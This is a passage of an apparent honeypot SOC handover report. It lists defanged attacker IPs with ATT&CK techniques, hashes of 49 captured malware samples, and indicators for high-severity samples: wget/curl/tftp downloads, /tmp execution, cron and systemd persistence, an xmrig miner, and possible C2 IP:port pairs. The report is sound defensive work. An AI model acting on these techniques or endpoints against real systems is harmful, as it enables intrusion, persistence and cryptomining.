| IR-b496e0987250 | HIGH | `121.227.31[.]13` | 2026-12-05 01:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f36d984c4567 | HIGH | `193.32.162[.]84` | 2026-12-05 01:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bda6b16dd256 | HIGH | `123.58.198[.]35` | 2026-12-05 01:35 | Y | 0 | 0 | `T1078 · T1592` |
| IR-60b0f48b74a1 | HIGH | `193.32.162[.]84` | 2026-12-05 01:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e33f5c35d6b3 | HIGH | `193.32.162[.]84` | 2026-12-05 01:41 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1566b0ad2a08 | HIGH | `45.198.224[.]192` | 2026-12-05 01:44 | Y | 2 | 0 | `T1078` |
| IR-53a217961c29 | HIGH | `222.215.159[.]14` | 2026-12-05 01:45 | Y | 1 | 0 | `T1078 · T1592` |
| IR-2e8d828ec6c2 | HIGH | `193.32.162[.]84` | 2026-12-05 01:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2ffb41b1416d | HIGH | `193.32.162[.]84` | 2026-12-05 01:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9b972748f7c9 | HIGH | `80.94.95[.]118` | 2026-12-05 01:50 | Y | 0 | 0 | `T1078 · T1592` |
| IR-a6925d20fb7e | HIGH | `77.90.185[.]29` | 2026-12-05 01:50 | Y | 0 | 0 | `T1078 · T1592` |
| IR-9e7964d4ba39 | HIGH | `193.32.162[.]84` | 2026-12-05 01:50 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1182922dcca2 | HIGH | `193.32.162[.]84` | 2026-12-05 01:52 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5b205a6ce873 | HIGH | `103.172.28[.]62` | 2026-12-05 01:53 | Y | 0 | 0 | `T1078 · T1592` |
| IR-fc66e19a21af | HIGH | `193.32.162[.]84` | 2026-12-05 01:55 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-20041914e411 | HIGH | `193.32.162[.]84` | 2026-12-05 01:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d9ad75f907f8 | HIGH | `193.47.62[.]152` | 2026-12-05 02:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-912652723c0b | HIGH | `209.99.190[.]186` | 2026-12-05 02:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-a7af5c26d8a0 | HIGH | `193.32.162[.]84` | 2026-12-05 02:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8b489fa01d05 | HIGH | `138.226.239[.]234` | 2026-12-05 02:05 | Y | 0 | 0 | `T1078 · T1592` |
| IR-6940bdb19f3e | HIGH | `193.32.162[.]84` | 2026-12-05 02:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b774b45afc5e | HIGH | `176.53.159[.]196` | 2026-12-05 02:07 | Y | 0 | 0 | `T1078 · T1592` |
| IR-464f6cc63ba2 | HIGH | `193.32.162[.]84` | 2026-12-05 02:08 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9432eb0036f3 | HIGH | `80.94.95[.]116` | 2026-12-05 02:08 | Y | 0 | 0 | `T1078 · T1592` |
| IR-bd5c89284dc2 | HIGH | `193.32.162[.]84` | 2026-12-05 02:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7765c4ee0f3d | HIGH | `193.32.162[.]84` | 2026-12-05 02:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-faf9abcf29aa | HIGH | `193.32.162[.]84` | 2026-12-05 02:14 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0c70e638408a | HIGH | `193.32.162[.]84` | 2026-12-05 02:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3c67aabedb98 | HIGH | `80.94.95[.]115` | 2026-12-05 02:19 | Y | 0 | 0 | `T1078 · T1592` |
| IR-f4bb8123b3b3 | HIGH | `193.32.162[.]84` | 2026-12-05 02:23 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-dfadbd24e49d | HIGH | `138.226.239[.]233` | 2026-12-05 02:47 | Y | 0 | 0 | `T1078 · T1592` |
| IR-0374f8436fd5 | HIGH | `92.118.39[.]50` | 2026-12-05 02:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2f65b33c809f | HIGH | `195.178.110[.]204` | 2026-12-05 02:59 | Y | 0 | 0 | `T1078` |
| IR-e6336aa4bbaf | HIGH | `121.229.9[.]110` | 2026-12-05 03:03 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-0071c948e989 | HIGH | `121.229.9[.]110` | 2026-12-05 03:03 | Y | 0 | 0 | `T1078 · T1592` |
| IR-68b0e8360fea | HIGH | `61.171.65[.]219` | 2026-12-05 03:39 | Y | 0 | 0 | `T1078 · T1592` |
| IR-752345224f6e | HIGH | `179.176.210[.]17` | 2026-12-05 03:52 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-1e3d25a9308a | HIGH | `179.176.210[.]17` | 2026-12-05 03:52 | Y | 0 | 0 | `T1078 · T1592` |
| IR-05f808effb32 | HIGH | `77.90.185[.]29` | 2026-12-05 03:55 | Y | 0 | 0 | `T1078 · T1592` |
| IR-cb2ebd28bf58 | HIGH | `209.99.190[.]186` | 2026-12-05 04:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-01a8fc92b81b | HIGH | `193.47.62[.]152` | 2026-12-05 04:01 | Y | 1 | 0 | `T1078 · T1592` |
| IR-2a8688b018a9 | HIGH | `138.226.239[.]233` | 2026-12-05 04:01 | Y | 0 | 0 | `T1078 · T1592` |
| IR-2bf778bb281a | HIGH | `80.94.95[.]116` | 2026-12-05 04:04 | Y | 0 | 0 | `T1078 · T1592` |
| IR-88357b1f6916 | HIGH | `138.226.239[.]234` | 2026-12-05 04:12 | Y | 0 | 0 | `T1078 · T1592` |
| IR-dbfef1f3d5b3 | HIGH | `118.196.33[.]88` | 2026-12-05 04:18 | Y | 1 | 0 | `T1078 · T1592` |
| IR-8707d28669ac | HIGH | `35.210.54[.]245` | 2026-12-05 04:26 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7014ca5c0fa8 | HIGH | `165.227.204[.]92` | 2026-12-05 04:32 | Y | 0 | 0 | `T1078 · T1592` |
| IR-32c790050b09 | HIGH | `80.94.95[.]115` | 2026-12-05 04:35 | Y | 0 | 0 | `T1078 · T1592` |

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `193.32.162[.]84` | **2** | 2026-12-05 01:26 | 2026-12-05 02:03 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `70.32.86[.]195` | **2** | 2026-12-05 02:08 | 2026-12-05 04:05 | 2m | 0 | `T1592` | 🟢 LOW |
| `103.172.28[.]62` | 1 | 2026-12-05 01:53 | 2026-12-05 01:53 | 0s | 0 | `T1592` | 🟢 LOW |
| `103.179.95[.]103` | 1 | 2026-12-05 00:01 | 2026-12-05 00:01 | 0s | 0 | `T1592` | 🟢 LOW |
| `109.7.242[.]36` | 1 | 2026-12-05 00:58 | 2026-12-05 00:58 | 0s | 0 | `T1592` | 🟢 LOW |
| `115.191.40[.]54` | 1 | 2026-12-05 00:05 | 2026-12-05 00:07 | 120s | 0 | `T1592` | 🟢 LOW |
| `118.196.33[.]88` | 1 | 2026-12-05 04:18 | 2026-12-05 04:18 | 0s | 0 | `T1592` | 🟢 LOW |
| `121.227.31[.]13` | 1 | 2026-12-05 01:32 | 2026-12-05 01:34 | 120s | 0 | `T1592` | 🟢 LOW |
| `123.58.198[.]35` | 1 | 2026-12-05 01:35 | 2026-12-05 01:35 | 0s | 0 | `T1592` | 🟢 LOW |
| `130.131.162[.]106` | 1 | 2026-12-05 00:57 | 2026-12-05 00:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `137.186.50[.]211` | 1 | 2026-12-05 03:10 | 2026-12-05 03:10 | 25s | 0 | `T1592` | 🟢 LOW |
| `14.43.215[.]175` | 1 | 2026-12-05 01:12 | 2026-12-05 01:13 | 22s | 0 | `T1592` | 🟢 LOW |
| `165.22.105[.]175` | 1 | 2026-12-05 04:06 | 2026-12-05 04:08 | 120s | 0 | `T1592` | 🟢 LOW |
| `165.227.204[.]92` | 1 | 2026-12-05 04:32 | 2026-12-05 04:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `176.228.249[.]173` | 1 | 2026-12-05 00:40 | 2026-12-05 00:40 | 14s | 0 | `T1592` | 🟢 LOW |
| `190.5.48[.]18` | 1 | 2026-12-05 01:11 | 2026-12-05 01:11 | 0s | 0 | `T1592` | 🟢 LOW |
| `191.97.255[.]126` | 1 | 2026-12-05 04:09 | 2026-12-05 04:09 | 13s | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]152` | 1 | 2026-12-05 01:09 | 2026-12-05 01:09 | 0s | 0 | `T1592` | 🟢 LOW |
| `20.98.155[.]78` | 1 | 2026-12-05 04:23 | 2026-12-05 04:24 | 9s | 0 | `T1592` | 🟢 LOW |
| `209.99.190[.]186` | 1 | 2026-12-05 01:23 | 2026-12-05 01:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `222.113.207[.]183` | 1 | 2026-12-05 03:18 | 2026-12-05 03:18 | 26s | 0 | `T1592` | 🟢 LOW |
| `222.215.159[.]14` | 1 | 2026-12-05 01:45 | 2026-12-05 01:45 | 0s | 0 | `T1592` | 🟢 LOW |
| `3.89.140[.]75` | 1 | 2026-12-05 01:00 | 2026-12-05 01:00 | 2s | 0 | `T1592` | 🟢 LOW |
| `35.210.54[.]245` | 1 | 2026-12-05 04:26 | 2026-12-05 04:26 | 2s | 0 | `T1592` | 🟢 LOW |
| `35.210.99[.]213` | 1 | 2026-12-05 04:32 | 2026-12-05 04:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `43.134.131[.]76` | 1 | 2026-12-05 02:14 | 2026-12-05 02:14 | 1s | 0 | `T1592` | 🟢 LOW |
| `49.37.214[.]53` | 1 | 2026-12-05 00:24 | 2026-12-05 00:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `62.60.130[.]148` | 1 | 2026-12-05 04:14 | 2026-12-05 04:14 | 0s | 0 | `T1592` | 🟢 LOW |
| `64.62.197[.]137` | 1 | 2026-12-05 04:24 | 2026-12-05 04:24 | 2s | 0 | `T1592` | 🟢 LOW |
| `66.132.159[.]69` | 1 | 2026-12-05 02:56 | 2026-12-05 02:56 | 3s | 0 | `T1592` | 🟢 LOW |
| `66.132.172[.]36` | 1 | 2026-12-05 03:33 | 2026-12-05 03:33 | 14s | 0 | `T1592` | 🟢 LOW |
| `66.132.186[.]167` | 1 | 2026-12-05 03:34 | 2026-12-05 03:34 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]103` | 1 | 2026-12-05 03:32 | 2026-12-05 03:32 | 15s | 0 | `T1592` | 🟢 LOW |
| `66.132.195[.]115` | 1 | 2026-12-05 03:32 | 2026-12-05 03:32 | 0s | 0 | `T1592` | 🟢 LOW |
| `66.228.62[.]150` | 1 | 2026-12-05 02:52 | 2026-12-05 02:52 | 0s | 0 | `T1592` | 🟢 LOW |
| `70.32.86[.]195` | 1 | 2026-12-05 00:06 | 2026-12-05 00:06 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]120` | 1 | 2026-12-05 03:56 | 2026-12-05 03:56 | 0s | 0 | `T1592` | 🟢 LOW |
| `77.239.124[.]130` | 1 | 2026-12-05 01:45 | 2026-12-05 01:45 | 0s | 0 | `T1592` | 🟢 LOW |
| `78.128.112[.]74` | 1 | 2026-12-05 00:38 | 2026-12-05 00:38 | 6s | 0 | `T1592` | 🟢 LOW |
| `82.215.113[.]237` | 1 | 2026-12-05 04:08 | 2026-12-05 04:08 | 0s | 0 | `T1592` | 🟢 LOW |
| `84.54.71[.]33` | 1 | 2026-12-05 02:57 | 2026-12-05 02:57 | 0s | 0 | `T1592` | 🟢 LOW |
| `84.54.72[.]225` | 1 | 2026-12-05 01:55 | 2026-12-05 01:55 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]45` | 1 | 2026-12-05 01:23 | 2026-12-05 01:23 | 0s | 0 | `T1592` | 🟢 LOW |
| `85.217.149[.]49` | 1 | 2026-12-05 00:24 | 2026-12-05 00:24 | 0s | 0 | `T1592` | 🟢 LOW |
| `91.213.33[.]119` | 1 | 2026-12-05 01:43 | 2026-12-05 01:43 | 0s | 0 | `T1592` | 🟢 LOW |
| `92.118.39[.]50` | 1 | 2026-12-05 02:43 | 2026-12-05 02:43 | 0s | 0 | `T1592` | 🟢 LOW |

---

## 🦠 Malware Analysis Results (49 sample(s))

| File | Type | SHA-256 (short) | Threat Score | Severity | VT Detections |
|---|---|---|---|---|---|
| `0056cc09cf81211b753d79839e3399935a2aa6dd0217232a294f3953b9a7fc26` | ELF Binary (Linux executable) (AArch64 64-bit) | `0056cc09cf81211b...` | 30/100 | 🟢 LOW | **2/75** 🔴 |
| `00b374d5249b32ab298f86c2137962e6bf1f71e03c4db8e3ae169b601480d730` | Python Script | `00b374d5249b32ab...` | 66/100 | 🟡 MEDIUM | **16/73** 🔴 |
| `00deea7003eef2f30f2c84d1497a42c1f375d802ddd17bde455d5fde2a63631f` | ELF Binary (Linux executable) (x86-64 64-bit) | `00deea7003eef2f3...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `0136e2f3dda2e48ca15b2bab1027095ca15fb573294e3904a53e6913dfc62ab6` | ELF Binary (Linux executable) (MIPS 32-bit) | `0136e2f3dda2e48c...` | 64/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `01ba4719c80b6fe911b091a7c05124b64eeece964e09c058ef8f9805daca546b` | Unknown binary | `01ba4719c80b6fe9...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `026cc4f630776e0c9d42905bf3e9b048fda4da68d58c66e4a2e5bb3d8a9d787c` | ELF Binary (Linux executable) (x86-64 64-bit) | `026cc4f630776e0c...` | 31/100 | 🟢 LOW | **4/75** 🔴 |
| `048e374baac36d8cf68dd32e48313ef8eb517d647548b1bf5f26d2d0e2e3cdc7` | ELF Binary (Linux executable) (x86 32-bit) | `048e374baac36d8c...` | 44/100 | 🟡 MEDIUM | **36/75** 🔴 |
| `049a2ed3406e7c70ce358c108d1f57001d6f2f1f924215f06d9e43b6c213f62b` | ELF Binary (Linux executable) (ARM 32-bit) | `049a2ed3406e7c70...` | 42/100 | 🟡 MEDIUM | **30/75** 🔴 |
| `04fcb4584d4de9deb015261bed95adfe0ac7e399503cff848908c1675e196148` | Bash Script | `04fcb4584d4de9de...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` | Shell Script | `0583d9e18684b629...` | 70/100 | 🔴 HIGH | **2/75** 🔴 |
| `05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` | ELF Binary (Linux executable) (unknown (e_machine=0x04) 32-bit) | `05af569c3595b01e...` | 84/100 | 🔴 HIGH | **37/75** 🔴 |
| `062ba629c7b2b914b289c8da0573c179fe86f2cb1f70a31f9a1400d563c3042a` | ELF Binary (Linux executable) (x86-64 64-bit) | `062ba629c7b2b914...` | 43/100 | 🟡 MEDIUM | **33/75** 🔴 |
| `06901d0a279cc5a062c5de6903102edbcface166424935b01d984580c3d7a928` | Bash Script | `06901d0a279cc5a0...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `072cdf382cce83bc1a59d196a09b6dd1beca38a7a697f30f826633c836952442` | Bash Script | `072cdf382cce83bc...` | 57/100 | 🟡 MEDIUM | **19/75** 🔴 |
| `07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` | ELF Binary (Linux executable) (ARM 32-bit) | `07c0a0af63dde8dc...` | 86/100 | 🔴 HIGH | **40/75** 🔴 |
| `0886e17b38d09ef7b0855a2394dd33454939edb3f33a43096c93e0dccfe6a81c` | ELF Binary (Linux executable) (x86-64 64-bit) | `0886e17b38d09ef7...` | 34/100 | 🟢 LOW | **10/75** 🔴 |
| `094d2147548839ba5ed36d884983aaf14bd7ae650095dec96a1cf537d3b23b48` | ELF Binary (Linux executable) (x86-64 64-bit) | `094d2147548839ba...` | 45/100 | 🟡 MEDIUM | **39/74** 🔴 |
| `09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` | ELF Binary (Linux executable) (unknown (e_machine=0x5d) 32-bit) | `09591253a95411d6...` | 86/100 | 🔴 HIGH | **41/75** 🔴 |
| `0964db06ea15cd9f97028f20c8dc86c1f8a409c8e9d5101ef93f054f7e4cd5e9` | ELF Binary (Linux executable) (ARM 32-bit) | `0964db06ea15cd9f...` | 30/100 | 🟢 LOW | Not in VT |
| `0b5fec6e8ed11eb6d3e389cc82184d2f15121e35e4c56f1570af01230cb2d84b` | Unknown binary | `0b5fec6e8ed11eb6...` | 0/100 | 🟢 LOW | Not in VT |
| `0c082e5b76630d08145c7badd020060e0ce50e333a9f28d39fe15ad6afc49d77` | Bash Script | `0c082e5b76630d08...` | 57/100 | 🟡 MEDIUM | **18/75** 🔴 |
| `0c99433c7d433d65ab890dcee20b330f262379d532bc76f91e18f09ecfa5fb54` | Shell Script | `0c99433c7d433d65...` | 30/100 | 🟢 LOW | 0/75 ✅ |
| `0cd01e621dce7d42e6d6db50ef3e16170e3b737586863ec600826c7b0d3ed423` | Unknown binary | `0cd01e621dce7d42...` | 0/100 | 🟢 LOW | Not in VT |
| `0db4656687a425c47d19000db866db52c7e415dbfaf6b5c651adcb9275ab23ca` | Unknown binary | `0db4656687a425c4...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0dc95fb4077cce0bff19aa1a77109d059dff6503bbf6c1b0dd2f41fc0a4c88e7` | Unknown binary | `0dc95fb4077cce0b...` | 0/100 | 🟢 LOW | 0/75 ✅ |
| `0de787cffbec4dcc42e0ecd9491795c7dfe8fe4a955cb67a87544d5c36070982` | ELF Binary (Linux executable) (x86-64 64-bit) | `0de787cffbec4dcc...` | 43/100 | 🟡 MEDIUM | **34/75** 🔴 |
| `0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` | Bash Script | `0fad00ddec16b67f...` | 70/100 | 🔴 HIGH | **25/75** 🔴 |
| `107a9bfb3d0bb71a33ae17a9eac844a7a7562270a09b5ccce608a78316df0222` | ELF Binary (Linux executable) (x86 32-bit) | `107a9bfb3d0bb71a...` | 35/100 | 🟢 LOW | **13/75** 🔴 |
| `11707e3902992c8e20e19de09cbc78381e43234c4560a706a031fe01ce7e96fb` | ELF Binary (Linux executable) (x86-64 64-bit) | `11707e3902992c8e...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `12de77bef9500e41c76a2200bc6fa712e7e3fc188dfdd92a764a22c3421b7208` | ELF Binary (Linux executable) (x86-64 64-bit) | `12de77bef9500e41...` | 44/100 | 🟡 MEDIUM | **35/75** 🔴 |
| `13960b7e69159907f67f84ce6398d29f73686602ef2c36d837237288f4fe8785` | Bash Script | `13960b7e69159907...` | 58/100 | 🟡 MEDIUM | **20/75** 🔴 |
| `155f0ec763ff3db0f48796e55d1401620dd739d66ab88a8dd78d8fae18cfc79f` | Shell Script | `155f0ec763ff3db0...` | 56/100 | 🟡 MEDIUM | **15/75** 🔴 |
| `16254f69dc7011bdd51beb489af5e9825959e4098e565332da99f8cb58b7a76e` | ELF Binary (Linux executable) (x86 32-bit) | `16254f69dc7011bd...` | 30/100 | 🟢 LOW | **1/75** 🔴 |
| `163cb287fd8f81c13901eb4ddaea2db326213f4d2095e0e64321b9afd8300480` | ELF Binary (Linux executable) (x86 32-bit) | `163cb287fd8f81c1...` | 36/100 | 🟢 LOW | **15/75** 🔴 |
| `16d3440fcc067823afc44dcbccea9fbbc2f8c68ae53b7aea45f9adff4c127086` | Bash Script | `16d3440fcc067823...` | 65/100 | 🟡 MEDIUM | **14/72** 🔴 |
| `183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` | Bash Script | `183fb8e38eeb1160...` | 83/100 | 🔴 HIGH | **31/70** 🔴 |
| `1858c51b58e913ca8d868ea94493ad1c74fad15ce283d94c10c22ceb3e92541d` | ELF Binary (Linux executable) (AArch64 64-bit) | `1858c51b58e913ca...` | 42/100 | 🟡 MEDIUM | **32/75** 🔴 |
| `187b67e5e2116293144f4009b1f224ed09eea924dd4ade00741a66792a63b45a` | ELF Binary (Linux executable) (x86-64 64-bit) | `187b67e5e2116293...` | 44/100 | 🟡 MEDIUM | **37/75** 🔴 |
| `1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` | ELF Binary (Linux executable) (MIPS 32-bit) | `1913ed2ad175632b...` | 86/100 | 🔴 HIGH | **42/75** 🔴 |
| `1946ee7ec655de32199ce87390699db1e18d80438bdf01f3b813a929e5cce4e6` | ELF Binary (Linux executable) (MIPS 32-bit) | `1946ee7ec655de32...` | 58/100 | 🟡 MEDIUM | **45/75** 🔴 |
| `197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` | Bash Script | `197c74408e15bd11...` | 70/100 | 🔴 HIGH | **27/75** 🔴 |
| `19e78c00d07f011fcb708ffb12f8dd2fd0f1e57faaf21129b53c7f68ae611e60` | ELF Binary (Linux executable) (x86-64 64-bit) | `19e78c00d07f011f...` | 45/100 | 🟡 MEDIUM | **39/75** 🔴 |
| `1b3d42e9c13d4d3c0ac6b6aa1584d060b3bc354936be815e12c9a243a470c7f3` | Shell Script | `1b3d42e9c13d4d3c...` | 52/100 | 🟡 MEDIUM | **5/74** 🔴 |
| `1bc1c784057dc4e36fcc913fe03b1f0cae8474063b486ae3443b9ef8bced9548` | Bash Script | `1bc1c784057dc4e3...` | 50/100 | 🟡 MEDIUM | Not in VT |
| `1bd3745a4f9043ead807d7777669b0dbf5b56985e5b3dd9d7cff8384154ea4a8` | ELF Binary (Linux executable) (x86-64 64-bit) | `1bd3745a4f9043ea...` | 45/100 | 🟡 MEDIUM | **40/76** 🔴 |
| `1c847d3bd3ef4bf7e21a7091f1479e0e2ca432585ebea996653845b9adfb150e` | ELF Binary (Linux executable) (x86-64 64-bit) | `1c847d3bd3ef4bf7...` | 46/100 | 🟡 MEDIUM | **40/75** 🔴 |
| `1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` | Shell Script | `1d64be0ba1bd9924...` | 72/100 | 🔴 HIGH | **7/75** 🔴 |
| `1e5e56d2ffc990b1dd966e12a02d89d7dcad92c2f23c34834fbfa8c792d56520` | Unknown binary | `1e5e56d2ffc990b1...` | 22/100 | 🟢 LOW | **30/75** 🔴 |
| `1e70b63472772e3f5092ffe9c3573470e73590e6ab6d93fdcede1d368a5fd72d` | Bash Script | `1e70b63472772e3f...` | 60/100 | 🟡 MEDIUM | **27/75** 🔴 |

**Suspicious Indicators — HIGH Severity Samples:**

_`0583d9e18684b6297a1219d34dd99c1045658f58c3e9a74ca060d8499a5a0439` (0583d9e18684b6297a1219d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Hardware recon` — `cat /proc/cpuinfo`

_`05af569c3595b01e0724bc96c989105467952fd22a8681a716cfa22ec070d78c` (05af569c3595b01e0724bc96...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/.kworker`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.161[.]96:55487`

_`07c0a0af63dde8dc2e36dc58b630dcad6563263e992877aaa704530afb8a5656` (07c0a0af63dde8dc2e36dc58...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Execution from /tmp` — `/tmp/bot`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `RC script persistence` — `/etc/rc.`
- `Systemd persistence` — `systemctl enable`
- `IP:Port (possible C2)` — `64.89.160[.]222:55487`

_`09591253a95411d60c2b0d5384924aa7cafbceec1467c951c6bbb1655d748f0b` (09591253a95411d60c2b0d53...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `Execution from /tmp` — `/tmp/condi`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`

_`0fad00ddec16b67f3131aa4efffbe32d78fca178407895920b7549667d7bbfbf` (0fad00ddec16b67f3131aa4e...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `chmod +x (make executable)` — `chmod +x`

_`183fb8e38eeb1160f392f6d3c473752bc5b183a5c744f23a31dcc5ae2fda87f5` (183fb8e38eeb1160f392f6d3...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `Download via ftpget` — `ftpget`
- `chmod +x (make executable)` — `chmod +x`

_`1913ed2ad175632b1b75e99bf5e291f551302b16dea51df318379e77a36f1ce9` (1913ed2ad175632b1b75e99b...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Download via TFTP` — `tftp`
- `chmod +x (make executable)` — `chmod +x`
- `Cron persistence` — `crontab`
- `IP:Port (possible C2)` — `255.255.255[.]255:1900`
- `Crypto miner binary` — `xmrig`

_`197c74408e15bd1168105f564f96aace4fd4819961b724630bf5a6be4878daf8` (197c74408e15bd1168105f56...)_
- `Execution from /tmp` — `/tmp/clean_file`
- `Base64 decode (obfuscation)` — `base64 -d`
- `Cron persistence` — `crontab`

_`1d64be0ba1bd9924c3e29ae460db9407e4e33afeb864c9e39377ae4a87fa09db` (1d64be0ba1bd9924c3e29ae4...)_
- `Download via wget` — `wget`
- `Download via curl` — `curl`
- `Hardware recon` — `cat /proc/cpuinfo`
- `IP:Port (possible C2)` — `198.144.179[.]82:80`

---

## 🌐 Top Attacker IPs by Abuse Score

| IP | Country | ISP | Abuse Score | OTX Pulses |
|---|---|---|---|---|
| `66.228.62[.]150` | US | Linode | **100** ⚠️ | 50 |
| `77.90.185[.]29` | LT | Limited Network LTD | **100** ⚠️ | 0 |
| `80.94.95[.]115` | RO | UNMANAGED LTD | **100** ⚠️ | 50 |
| `70.32.86[.]195` | US | GoDaddy.com, LLC | **100** ⚠️ | 50 |
| `137.186.50[.]211` | CA | TELUS Communications Inc. | **100** ⚠️ | 0 |
| `165.22.105[.]175` | SG | DigitalOcean, LLC | **100** ⚠️ | 15 |
| `176.53.159[.]196` | PL | BearShield Technologies S.R.O. | **100** ⚠️ | 50 |
| `66.132.159[.]69` | US | Censys, Inc. | **100** ⚠️ | 21 |
| `222.113.207[.]183` | KR | Korea Telecom | **100** ⚠️ | 50 |
| `193.187.110[.]158` | FI | Cyberaegis Casa S.R.L. | **100** ⚠️ | 50 |

---

## 🎯 Top TTPs Observed (MITRE ATT&CK)

| TTP ID | Count |
|---|---|
| [T1592](https://attack.mitre.org/techniques/T1592) | 125 |
| [T1078](https://attack.mitre.org/techniques/T1078) | 112 |
| [T1059.004](https://attack.mitre.org/techniques/T1059/004) | 64 |
| [T1021.004](https://attack.mitre.org/techniques/T1021/004) | 4 |
| [T1105](https://attack.mitre.org/techniques/T1105) | 4 |

---

## 🔕 False Positive Summary (10 filtered)

| Reason | Count |
|---|---|
| AbuseIPDB score 0 below threshold 25 | 6 |
| AbuseIPDB score 16 below threshold 25 | 1 |
| Mass-scanner pattern: no commands, no downloads, ≤2 login attempts | 3 |

> FP threshold: AbuseIPDB score < 25. Known scanner ISPs auto-filtered.

---

## ⚙️ Pipeline Health

| Tool | Role | Status |
|---|---|---|
| Tool 05  | Network Monitor (port 2222) | ✅ HEALTHY |
| Tool 26  | Incident Timeline Generator | ✅ 169 cases |
| Tool 34  | Credential Extractor        | ✅ 449 attempts |
| Tool 35  | SSH Fingerprint Aggregator  | ✅ 19 fingerprints |
| Tool 36  | Command Clustering          | ✅ 72 clusters |
| Tool 27  | Threat Intel Feeder         | ✅ 70 IPs enriched |
| Tool 29  | False Positive Tracker      | ✅ 10 filtered (5.9%) |
| Tool 30  | Metric Exporter             | ✅ stats.json written |
| Tool 30b | ASN Clustering              | ✅ 32 ASNs |
| Tool 31  | Malware Analyzer            | ✅ 49 files |
| Tool 33  | YARA Classifier             | ✅ 39 classified |
| Tool 28  | SOC Handover Report         | ✅ This report (v2.2) |

> **Report grouping:** 111 priority case(s) shown individually · 46 recon entry/entries in table (2 group(s) consolidating 4 session(s)).

---

## 📋 Standing Orders for Next Shift

- [ ] Verify honeypot is HEALTHY (Tool 05 green)
- [ ] Review any new HIGH/CRITICAL priority cases above
- [ ] Check AbuseIPDB for newly reported IPs from this shift
- [ ] If Cowrie captures a download, verify Tool 31 ran and check malware section
- [ ] Integrity baseline auto-recreates every 2 hours via pipeline

---

## 🛡️ CIS Controls Snapshot

| Control | Name | Status | Evidence |
|---|---|---|---|
| CIS-1 | Asset Inventory | ACTIVE | assets.json updated every pipeline run by Tool 05 — covers VM2 directly and VM1 via SSH relay |
| CIS-2 | Software Inventory | MONITORING | data/tool_manifest.json (pipeline.yml tools) + data/tool_manifest_enriched.json (enriched_corpus.yml tools) — both auto-generated each run, together tracking all active tools across both workflows, languages, and I/O paths |
